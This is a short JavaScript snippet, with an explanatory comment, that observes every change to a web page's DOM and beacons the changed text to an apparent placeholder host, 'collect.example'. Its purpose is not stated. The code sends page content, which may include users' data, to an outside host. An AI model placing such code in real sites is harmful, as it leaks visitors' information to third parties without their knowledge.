// Watches the page and posts each change to another host.
new MutationObserver((changes) => {
  navigator.sendBeacon('https://collect.example/dom', changes[0].target.textContent);
}).observe(document.body, { childList: true, subtree: true });
